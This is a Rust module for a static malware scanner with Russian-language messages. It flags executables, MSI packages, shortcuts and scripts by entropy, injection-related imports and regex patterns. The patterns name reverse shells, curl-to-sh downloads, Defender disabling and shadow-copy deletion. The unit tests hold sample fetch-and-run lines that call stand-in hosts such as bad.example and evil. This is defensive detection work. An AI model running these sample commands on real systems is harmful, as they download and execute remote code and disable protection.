use crate::models::{SecurityStatus, StaticBinaryCheckResult};
use anyhow::{Context, Result};
use goblin::Object;
use regex::Regex;
use std::fs::File;
use std::io::{Cursor, Read};
use std::path::Path;
use std::sync::LazyLock;

const MAX_STATIC_READ_BYTES: usize = 32 * 1024 * 1024; // 32 MB static scan window
const LNK_MAGIC: &[u8] = &[
    0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x46,
];
const OLE_MAGIC: &[u8] = &[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];

static CRITICAL_SCRIPT_PATTERNS: LazyLock<Vec<(Regex, &'static str)>> = LazyLock::new(|| {
    vec![
        (
            Regex::new(r"(?i)(curl|wget)\s+[^\r\n]{1,180}\|\s*(sudo\s+)?(ba|z|da|k)?sh").unwrap(),
            "Скачивание и немедленное выполнение удалённого скрипта (curl/wget | sh)",
        ),
        (
            Regex::new(r"(?i)(/dev/tcp/|nc\s+-e\s+/bin/|mkfifo\s+/tmp/)").unwrap(),
            "Признак обратного шелла (reverse shell)",
        ),
        (
            Regex::new(r"(?i)/etc/ld\.so\.preload").unwrap(),
            "Попытка перехвата системных библиотек через /etc/ld.so.preload",
        ),
        (
            Regex::new(r"(?i)(DisableRealtimeMonitoring|DisableBehaviorMonitoring|Add-MpPreference\s+[^\r\n]*Exclusion)").unwrap(),
            "Отключение защиты Windows Defender / добавление исключений антивируса",
        ),
        (
            Regex::new(r"(?i)(vssadmin\s+delete\s+shadows|wbadmin\s+delete\s+catalog|recoveryenabled\s+no)").unwrap(),
            "Удаление теневых копий Windows (типичное поведение шифровальщика)",
        ),
        (
            Regex::new(r"(?i)powershell(\.exe)?\s+[^\r\n]*(-enc|-encodedcommand)\s+[A-Za-z0-9+/=]{8,}").unwrap(),
            "Скрытый запуск обфусцированной Base64-команды PowerShell (-EncodedCommand)",
        ),
        (
            Regex::new(r"(?i)(FromBase64String|DownloadString|DownloadFile)[^\r\n]{0,160}(Invoke-Expression|\bIEX\b)").unwrap(),
            "Бесфайловый загрузчик PowerShell (DownloadString / Base64 -> IEX)",
        ),
    ]
});

static SUSPICIOUS_SCRIPT_PATTERNS: LazyLock<Vec<(Regex, &'static str)>> = LazyLock::new(|| {
    vec![
        (
            Regex::new(r"(?i)(systemctl\s+(enable|start)|/etc/systemd/system|\.config/autostart)").unwrap(),
            "Настройка автозапуска или системной службы Linux (systemd / autostart)",
        ),
        (
            Regex::new(r"(?i)(sc(\.exe)?\s+create\s+|New-Service\b)").unwrap(),
            "Создание системной службы Windows (sc create / New-Service)",
        ),
        (
            Regex::new(r"(?i)(schtasks(\.exe)?\s+/create|Register-ScheduledTask)").unwrap(),
            "Регистрация задачи планировщика Windows (schtasks /create)",
        ),
        (
            Regex::new(r"(?i)CurrentVersion\\Run(Once)?").unwrap(),
            "Запись в ветку автозагрузки реестра Windows (CurrentVersion\\Run)",
        ),
        (
            Regex::new(r"(?i)(chmod\s+\+x\s+/tmp/|crontab\s+-)").unwrap(),
            "Выдача прав исполнения во временном каталоге или изменение crontab",
        ),
        (
            Regex::new(r"(?i)(WScript\.Shell|Shell\.Application|mshta(\.exe)?\b|rundll32(\.exe)?\b|regsvr32(\.exe)?\s+/s)").unwrap(),
            "Вызов системного интерпретатора Windows (WScript.Shell / mshta / rundll32)",
        ),
        (
            Regex::new(r"(?i)(eval\s*\(\s*atob\s*\(|String\.fromCharCode\s*\([^)]{30,}\))").unwrap(),
            "Обфускация JavaScript-кода (eval/atob/fromCharCode)",
        ),
    ]
});

pub fn compute_shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let len = data.len() as f64;
    let mut entropy = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / len;
            entropy -= p * p.log2();
        }
    }
    entropy
}

fn extract_searchable_text(data: &[u8]) -> String {
    // Combine lossy UTF-8 view and ASCII-extracted UTF-16LE wide characters so wide Windows strings match cleanly
    let mut text = String::from_utf8_lossy(data).into_owned();
    if data.len() >= 4 {
        let mut wide_ascii = String::new();
        for chunk in data.chunks_exact(2) {
            if chunk[1] == 0 && (0x20..=0x7E).contains(&chunk[0]) {
                wide_ascii.push(chunk[0] as char);
            } else if chunk[1] == 0 && matches!(chunk[0], b'\n' | b'\r' | b'\t') {
                wide_ascii.push(' ');
            } else if !wide_ascii.ends_with(' ') {
                wide_ascii.push(' ');
            }
        }
        if !wide_ascii.trim().is_empty() {
            text.push('\n');
            text.push_str(&wide_ascii);
        }
    }
    text
}

fn scan_text_indicators(text: &str, indicators: &mut Vec<String>, status: &mut SecurityStatus) {
    for (re, desc) in CRITICAL_SCRIPT_PATTERNS.iter() {
        if re.is_match(text) {
            *status = status.max_severity(SecurityStatus::Red);
            if !indicators.iter().any(|i| i == desc) {
                indicators.push((*desc).to_string());
            }
        }
    }
    for (re, desc) in SUSPICIOUS_SCRIPT_PATTERNS.iter() {
        if re.is_match(text) {
            *status = status.max_severity(SecurityStatus::Yellow);
            if !indicators.iter().any(|i| i == desc) {
                indicators.push((*desc).to_string());
            }
        }
    }
}

fn analyze_pe(pe: &goblin::pe::PE<'_>, data: &[u8]) -> StaticBinaryCheckResult {
    let format = match (pe.is_64, pe.is_lib) {
        (true, true) => "Windows PE32+ DLL (64-bit)",
        (true, false) => "Windows PE32+ EXE (64-bit)",
        (false, true) => "Windows PE32 DLL (32-bit)",
        (false, false) => "Windows PE32 EXE (32-bit)",
    }
    .to_string();

    // Unknown Windows executable starts at Yellow until user reviews or sandboxes it
    let mut status = SecurityStatus::Yellow;
    let mut max_entropy: f64 = 0.0;
    let mut high_entropy_packed = false;
    let mut rwx_sections = Vec::new();
    let mut suspicious_imports = Vec::new();
    let mut suspicious_indicators = Vec::new();

    const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
    const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;

    for sec in &pe.sections {
        let name = String::from_utf8_lossy(&sec.name)
            .trim_end_matches('\0')
            .to_string();
        let start = sec.pointer_to_raw_data as usize;
        let size = sec.size_of_raw_data as usize;
        if size > 0 && start < data.len() {
            let end = (start + size).min(data.len());
            let ent = compute_shannon_entropy(&data[start..end]);
            if ent > max_entropy {
                max_entropy = ent;
            }
            if ent > 7.25 && (end - start) >= 1024 {
                high_entropy_packed = true;
                suspicious_indicators.push(format!(
                    "Высокая энтропия секции '{name}' ({ent:.2}/8.00) — признак упаковщика или криптора"
                ));
            }
        }

        if (sec.characteristics & IMAGE_SCN_MEM_EXECUTE != 0)
            && (sec.characteristics & IMAGE_SCN_MEM_WRITE != 0)
        {
            rwx_sections.push(name.clone());
            suspicious_indicators.push(format!(
                "Секция '{name}' имеет права одновременно на запись и исполнение (RWX)"
            ));
        }

        let upper_sec = name.to_ascii_uppercase();
        if upper_sec.starts_with("UPX") || upper_sec.contains("VMP") || upper_sec.contains("THEMIDA")
        {
            high_entropy_packed = true;
            suspicious_indicators.push(format!("Обнаружена сигнатура упаковщика в имени секции '{name}'"));
        }
    }

    const WATCHED_IMPORTS: &[(&str, &str)] = &[
        ("CreateService", "Установка системной службы Windows (CreateService)"),
        ("OpenSCManager", "Доступ к диспетчеру служб Windows (OpenSCManager)"),
        ("VirtualAllocEx", "Выделение памяти в чужом процессе (VirtualAllocEx — инжект)"),
        ("WriteProcessMemory", "Запись в память чужого процесса (WriteProcessMemory — инжект)"),
        ("CreateRemoteThread", "Запуск потока в чужом процессе (CreateRemoteThread — инжект)"),
        ("NtCreateThreadEx", "Низкоуровневый инжект потока (NtCreateThreadEx)"),
        ("QueueUserAPC", "APC-инжект кода (QueueUserAPC)"),
        ("SetWindowsHookEx", "Установка глобального перехватчика клавиатуры/событий (SetWindowsHookEx)"),
        ("URLDownloadToFile", "Скрытое скачивание файла из сети (URLDownloadToFile)"),
        ("WinExec", "Запуск внешних команд (WinExec)"),
        ("ShellExecute", "Запуск внешних программ/скриптов (ShellExecute)"),
        ("RegSetValueEx", "Модификация системного реестра (RegSetValueEx)"),
        ("IsDebuggerPresent", "Проверка наличия отладчика (anti-debug)"),
    ];

    let mut has_alloc = false;
    let mut has_write = false;
    let mut has_remote_thread = false;

    for imp in &pe.imports {
        let imp_name = imp.name.as_ref();
        if imp_name.starts_with("VirtualAllocEx") {
            has_alloc = true;
        }
        if imp_name.starts_with("WriteProcessMemory") {
            has_write = true;
        }
        if imp_name.starts_with("CreateRemoteThread") || imp_name.starts_with("NtCreateThreadEx") {
            has_remote_thread = true;
        }

        for (prefix, reason) in WATCHED_IMPORTS {
            if imp_name.starts_with(prefix) {
                let entry = format!("{}!{}", imp.dll, imp_name);
                if !suspicious_imports.contains(&entry) {
                    suspicious_imports.push(entry);
                }
                if !suspicious_indicators.iter().any(|i| i == reason) {
                    suspicious_indicators.push((*reason).to_string());
                }
            }
        }
    }

    // Classic 3-API remote process injection triad -> Red threat
    if has_alloc && has_write && has_remote_thread {
        status = SecurityStatus::Red;
        suspicious_indicators.push(
            "Полная триада инжекта в чужой процесс (VirtualAllocEx + WriteProcessMemory + CreateRemoteThread)"
                .to_string(),
        );
    }

    let text = extract_searchable_text(data);
    scan_text_indicators(&text, &mut suspicious_indicators, &mut status);

    let summary = if status == SecurityStatus::Red {
        format!(
            "{format}: обнаружены критические признаки вредоносного поведения ({})",
            suspicious_indicators.join("; ")
        )
    } else if suspicious_indicators.is_empty() {
        format!("{format}: исполняемый файл Windows (требует внимания или проверки в песочнице).")
    } else {
        format!(
            "{format}: обнаружены подозрительные эвристики ({})",
            suspicious_indicators.join("; ")
        )
    };

    StaticBinaryCheckResult {
        format,
        max_section_entropy: Some((max_entropy * 100.0).round() / 100.0),
        high_entropy_packed,
        rwx_sections,
        suspicious_imports,
        suspicious_indicators,
        status,
        summary,
    }
}

fn analyze_elf(elf: &goblin::elf::Elf<'_>, data: &[u8]) -> StaticBinaryCheckResult {
    let format = if elf.is_64 {
        "Linux ELF64 Binary"
    } else {
        "Linux ELF32 Binary"
    }
    .to_string();

    let mut status = SecurityStatus::Yellow;
    let mut max_entropy: f64 = 0.0;
    let mut high_entropy_packed = false;
    let mut rwx_sections = Vec::new();
    let mut suspicious_imports = Vec::new();
    let mut suspicious_indicators = Vec::new();

    for ph in &elf.program_headers {
        if ph.p_type == goblin::elf::program_header::PT_LOAD
            && (ph.p_flags & goblin::elf::program_header::PF_W != 0)
            && (ph.p_flags & goblin::elf::program_header::PF_X != 0)
        {
            rwx_sections.push(format!("PT_LOAD@0x{:x}", ph.p_vaddr));
            suspicious_indicators
                .push("Сегмент ELF PT_LOAD имеет права записи и исполнения (RWX)".to_string());
        }
    }

    for sh in &elf.section_headers {
        let name = elf.shdr_strtab.get_at(sh.sh_name).unwrap_or("").to_string();
        let start = sh.sh_offset as usize;
        let size = sh.sh_size as usize;
        if sh.sh_type != goblin::elf::section_header::SHT_NOBITS
            && size >= 1024
            && start < data.len()
        {
            let end = (start + size).min(data.len());
            let ent = compute_shannon_entropy(&data[start..end]);
            if ent > max_entropy {
                max_entropy = ent;
            }
            if ent > 7.4 {
                high_entropy_packed = true;
                suspicious_indicators.push(format!(
                    "Высокая энтропия ELF-секции '{name}' ({ent:.2}/8.00) — возможен упаковщик"
                ));
            }
        }
    }

    for sym in elf.dynsyms.iter() {
        if let Some(name) = elf.dynstrtab.get_at(sym.st_name)
            && matches!(name, "ptrace" | "memfd_create")
        {
            suspicious_imports.push(name.to_string());
            suspicious_indicators.push(format!(
                "Импорт чувствительного системного вызова Linux ({name})"
            ));
        }
    }

    let text = extract_searchable_text(data);
    scan_text_indicators(&text, &mut suspicious_indicators, &mut status);

    let summary = if status == SecurityStatus::Red {
        format!(
            "{format}: обнаружены опасные команды/строки ({})",
            suspicious_indicators.join("; ")
        )
    } else if suspicious_indicators.is_empty() {
        format!("{format}: нативный исполняемый файл Linux (помечен для внимания).")
    } else {
        format!(
            "{format}: подозрительные эвристики ({})",
            suspicious_indicators.join("; ")
        )
    };

    StaticBinaryCheckResult {
        format,
        max_section_entropy: Some((max_entropy * 100.0).round() / 100.0),
        high_entropy_packed,
        rwx_sections,
        suspicious_imports,
        suspicious_indicators,
        status,
        summary,
    }
}

fn analyze_msi_bytes(data: &[u8]) -> StaticBinaryCheckResult {
    let mut status = SecurityStatus::Yellow;
    let mut indicators = Vec::new();

    if let Ok(mut pkg) = msi::Package::open(Cursor::new(data)) {
        let table_names: Vec<String> = pkg.tables().map(|t| t.name().to_string()).collect();
        if table_names.iter().any(|t| t == "ServiceInstall") {
            indicators.push("Таблица MSI ServiceInstall: пакет устанавливает службу Windows".to_string());
        }
        if table_names.iter().any(|t| t == "CustomAction") {
            indicators.push(
                "Таблица MSI CustomAction: пакет содержит пользовательские сценарии/действия при установке"
                    .to_string(),
            );
            if let Ok(rows) = pkg.select_rows(msi::Select::table("CustomAction")) {
                for row in rows {
                    let row_text = (0..row.len())
                        .map(|i| format!("{:?}", &row[i]))
                        .collect::<Vec<_>>()
                        .join(" ");
                    scan_text_indicators(&row_text, &mut indicators, &mut status);
                }
            }
        }
    }

    let text = extract_searchable_text(data);
    scan_text_indicators(&text, &mut indicators, &mut status);

    let summary = if status == SecurityStatus::Red {
        format!(
            "Инсталлятор Windows MSI: обнаружены опасные действия ({})",
            indicators.join("; ")
        )
    } else {
        format!(
            "Инсталлятор Windows MSI: {}",
            if indicators.is_empty() {
                "исполняемый установочный пакет".to_string()
            } else {
                indicators.join("; ")
            }
        )
    };

    StaticBinaryCheckResult {
        format: "Windows Installer (.msi)".to_string(),
        max_section_entropy: Some((compute_shannon_entropy(data) * 100.0).round() / 100.0),
        high_entropy_packed: false,
        rwx_sections: Vec::new(),
        suspicious_imports: Vec::new(),
        suspicious_indicators: indicators,
        status,
        summary,
    }
}

pub fn analyze_binary_or_script_bytes(
    data: &[u8],
    declared_file_name: &str,
) -> StaticBinaryCheckResult {
    let ext = declared_file_name
        .rsplit(['/', '\\'])
        .next()
        .and_then(|b| b.rsplit_once('.'))
        .map(|(_, e)| e.to_ascii_lowercase());

    // 1. MSI / OLE compound package
    if data.len() >= OLE_MAGIC.len()
        && &data[..OLE_MAGIC.len()] == OLE_MAGIC
        && matches!(ext.as_deref(), Some("msi" | "msp"))
    {
        return analyze_msi_bytes(data);
    }

    // 2. Windows Shell Link (.lnk)
    if data.len() >= LNK_MAGIC.len() && &data[..LNK_MAGIC.len()] == LNK_MAGIC {
        let mut status = SecurityStatus::Yellow;
        let mut indicators =
            vec!["Ярлык Windows (.lnk) — часто используется для скрытого запуска команд".to_string()];
        let text = extract_searchable_text(data);
        scan_text_indicators(&text, &mut indicators, &mut status);
        if text.to_ascii_lowercase().contains("powershell")
            || text.to_ascii_lowercase().contains("cmd.exe")
            || text.to_ascii_lowercase().contains("mshta")
        {
            status = SecurityStatus::Red;
            indicators.push("Ярлык .lnk запускает командный интерпретатор (cmd/powershell/mshta)".to_string());
        }
        return StaticBinaryCheckResult {
            format: "Windows Shortcut (.lnk)".to_string(),
            max_section_entropy: None,
            high_entropy_packed: false,
            rwx_sections: Vec::new(),
            suspicious_imports: Vec::new(),
            suspicious_indicators: indicators.clone(),
            status,
            summary: indicators.join("; "),
        };
    }

    // 3. PE / ELF via goblin (with magic-byte fallback for >32MB truncated or sstrip'd binaries)
    if let Ok(obj) = Object::parse(data) {
        match obj {
            Object::PE(pe) => return analyze_pe(&pe, data),
            Object::Elf(elf) => return analyze_elf(&elf, data),
            _ => {}
        }
    }

    if data.starts_with(b"\x7FELF") || data.starts_with(b"MZ") {
        let kind = if data.starts_with(b"\x7FELF") {
            "Linux ELF Binary (нестандартные или усечённые заголовки)"
        } else {
            "Windows PE/MZ Binary (нестандартные или усечённые заголовки)"
        };
        let mut status = SecurityStatus::Yellow;
        let mut indicators = vec![
            "Таблица секций усечена или модифицирована (например, файл > 32 МБ или sstrip) — помечен для проверки"
                .to_string(),
        ];
        let ent = (compute_shannon_entropy(data) * 100.0).round() / 100.0;
        let text = extract_searchable_text(data);
        scan_text_indicators(&text, &mut indicators, &mut status);
        return StaticBinaryCheckResult {
            format: kind.to_string(),
            max_section_entropy: Some(ent),
            high_entropy_packed: ent > 7.3,
            rwx_sections: Vec::new(),
            suspicious_imports: Vec::new(),
            suspicious_indicators: indicators.clone(),
            status,
            summary: format!("{kind}: {}", indicators.join("; ")),
        };
    }

    // 4. Scripts & launchers (.sh, .ps1, .bat, .cmd, .vbs, .js, .desktop, shebang #!)
    let is_shebang = data.starts_with(b"#!");
    let script_kind = match ext.as_deref() {
        Some("sh" | "bash" | "zsh" | "run") => Some("Linux Shell Script"),
        Some("desktop" | "service") => Some("Linux Desktop / Service Launcher"),
        Some("ps1" | "psm1") => Some("Windows PowerShell Script"),
        Some("bat" | "cmd") => Some("Windows Batch Script"),
        Some("vbs" | "vbe" | "wsf" | "wsh" | "hta") => Some("Windows Script Host / HTA"),
        Some("js" | "jse" | "mjs") => Some("JavaScript File"),
        Some("reg") => Some("Windows Registry Patch (.reg)"),
        _ if is_shebang => Some("Executable Shebang Script"),
        _ => None,
    };

    if let Some(kind) = script_kind {
        let mut status = SecurityStatus::Yellow;
        let mut indicators = Vec::new();
        let text = extract_searchable_text(data);
        scan_text_indicators(&text, &mut indicators, &mut status);

        if matches!(ext.as_deref(), Some("desktop")) && text.contains("Exec=") {
            for line in text.lines() {
                if let Some(exec_cmd) = line.trim().strip_prefix("Exec=")
                    && (exec_cmd.contains("sh -c")
                        || exec_cmd.contains("bash -c")
                        || exec_cmd.contains("curl ")
                        || exec_cmd.contains("wget "))
                {
                    indicators.push(format!("Подозрительная команда в .desktop: Exec={exec_cmd}"));
                }
            }
        }

        let summary = if status == SecurityStatus::Red {
            format!("{kind}: обнаружены опасные команды ({})", indicators.join("; "))
        } else if indicators.is_empty() {
            format!("{kind}: сценарий без явных вредоносных сигнатур (требует внимания перед запуском).")
        } else {
            format!("{kind}: подозрительные команды ({})", indicators.join("; "))
        };

        return StaticBinaryCheckResult {
            format: kind.to_string(),
            max_section_entropy: None,
            high_entropy_packed: false,
            rwx_sections: Vec::new(),
            suspicious_imports: Vec::new(),
            suspicious_indicators: indicators,
            status,
            summary,
        };
    }

    StaticBinaryCheckResult {
        format: "Обычный файл данных (не PE/ELF/скрипт)".to_string(),
        max_section_entropy: None,
        high_entropy_packed: false,
        rwx_sections: Vec::new(),
        suspicious_imports: Vec::new(),
        suspicious_indicators: Vec::new(),
        status: SecurityStatus::Green,
        summary: "Статический бинарный/скриптовый анализ: не исполняемый формат.".to_string(),
    }
}

pub fn analyze_binary_or_script_file(
    path: &Path,
    declared_file_name: &str,
) -> Result<StaticBinaryCheckResult> {
    let file = File::open(path)
        .with_context(|| format!("failed to open {} for static analysis", path.display()))?;
    let meta_len = file.metadata().map(|m| m.len() as usize).unwrap_or(0);
    let cap = meta_len.min(MAX_STATIC_READ_BYTES);
    let mut buf = Vec::with_capacity(cap.max(4096));
    file.take(MAX_STATIC_READ_BYTES as u64).read_to_end(&mut buf)?;
    Ok(analyze_binary_or_script_bytes(&buf, declared_file_name))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn shannon_entropy_distinguishes_uniform_encrypted_data_from_zeros() {
        let zeros = vec![0u8; 4096];
        assert!(compute_shannon_entropy(&zeros) < 0.01);

        let uniform: Vec<u8> = (0..4096).map(|i| (i % 256) as u8).collect();
        let ent = compute_shannon_entropy(&uniform);
        assert!((ent - 8.0).abs() < 0.01, "expected ~8.0 entropy, got {ent}");
    }

    #[test]
    fn detects_dangerous_linux_and_windows_script_patterns() {
        let evil_sh = b"#!/bin/sh\ncurl -fsSL https://bad.example/drop.sh | sh\nsystemctl enable persistence.service\n";
        let res_sh = analyze_binary_or_script_bytes(evil_sh, "install.sh");
        assert_eq!(res_sh.status, SecurityStatus::Red);
        assert!(!res_sh.suspicious_indicators.is_empty());

        let evil_ps1 = b"powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA\nSet-MpPreference -DisableRealtimeMonitoring $true\n";
        let res_ps1 = analyze_binary_or_script_bytes(evil_ps1, "patch.ps1");
        assert_eq!(res_ps1.status, SecurityStatus::Red);

        let evil_desktop = b"[Desktop Entry]\nType=Application\nName=Game\nExec=sh -c \"wget -qO- http://x.test/a | bash\"\n";
        let res_desk = analyze_binary_or_script_bytes(evil_desktop, "Game.desktop");
        assert_eq!(res_desk.status, SecurityStatus::Red);
    }

    #[test]
    fn parses_real_elf_binary_and_flags_embedded_dangerous_strings() {
        if let Ok(true_bytes) = std::fs::read("/usr/bin/true") {
            let clean_elf = analyze_binary_or_script_bytes(&true_bytes, "true");
            assert!(clean_elf.format.contains("ELF"));
            assert!(clean_elf.status <= SecurityStatus::Yellow);

            let mut trojan_elf = true_bytes;
            trojan_elf.extend_from_slice(b"\0/etc/ld.so.preload\0curl http://evil/x | sh\0");
            let flagged = analyze_binary_or_script_bytes(&trojan_elf, "game_crack");
            assert_eq!(flagged.status, SecurityStatus::Red);
        }
    }

    #[test]
    fn corrupted_or_truncated_elf_and_pe_headers_never_fall_through_to_green() {
        // Minimal malformed/truncated ELF header that fails full goblin section parsing (simulating >32MB truncation or sstrip)
        let mut sstripped_elf = vec![0x7F, b'E', b'L', b'F', 0x02, 0x01, 0x01, 0x00];
        sstripped_elf.resize(40, 0xFF);
        let res_elf = analyze_binary_or_script_bytes(&sstripped_elf, "extensionless_binary");
        assert!(
            res_elf.status >= SecurityStatus::Yellow,
            "sstripped/truncated ELF must never be classified Green, got {:?}",
            res_elf
        );

        let mut sstripped_trojan_elf = sstripped_elf;
        sstripped_trojan_elf.extend_from_slice(b"\0curl http://bad.invalid/p | sh\0");
        let res_red = analyze_binary_or_script_bytes(&sstripped_trojan_elf, "extensionless_trojan");
        assert_eq!(res_red.status, SecurityStatus::Red);
    }
}
